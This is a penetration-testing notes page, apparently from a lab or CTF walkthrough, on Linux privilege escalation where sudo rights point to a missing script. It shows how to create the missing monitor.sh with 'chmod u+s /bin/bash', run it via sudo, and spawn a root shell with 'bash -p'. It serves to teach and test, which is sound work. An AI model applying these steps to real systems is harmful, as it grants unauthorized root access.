---
title: "Sudo Missing File Abuse | Linux Privilege Escalation"
description: >-
  Sudo (file not found) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: terminal
layout:
  title:
    visible: true
---

# Sudo Missing File

## What It Is

Sudoers privilege escalation starts with the commands a user can run through `sudo`. Misconfigured binaries, unsafe script arguments, symlink handling, and vulnerable sudo versions can turn limited sudo rights into a root shell. This specific page focuses on **Sudo (file not found)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
sudo -l
sudo --version
```

## Examples

We discover a vulnerability related to script execution with sudo privileges.

<figure><img src="../../.gitbook/assets/image (2575).png" alt=""><figcaption></figcaption></figure>

The `monitor.sh` file seems to be impossible, but we can create a script that will be run as root. We start by creating the necessary directories:

```bash
cd /home/nibbler
mkdir personal
cd !$
mkdir stuff
cd !$
```

We place the `monitor.sh` file with the following content:

```bash
chmod u+s /bin/bash
```

We then run the script with sudo privileges:

```bash
sudo /home/nibbler/personal/stuff/monitor.sh
```

This allows you to change the permissions of `/bin/bash` by adding the SUID bit. We then execute the following command to get a shell with root privileges:

```bash
bash -p
```

<figure><img src="../../.gitbook/assets/image (2576).png" alt=""><figcaption></figcaption></figure>
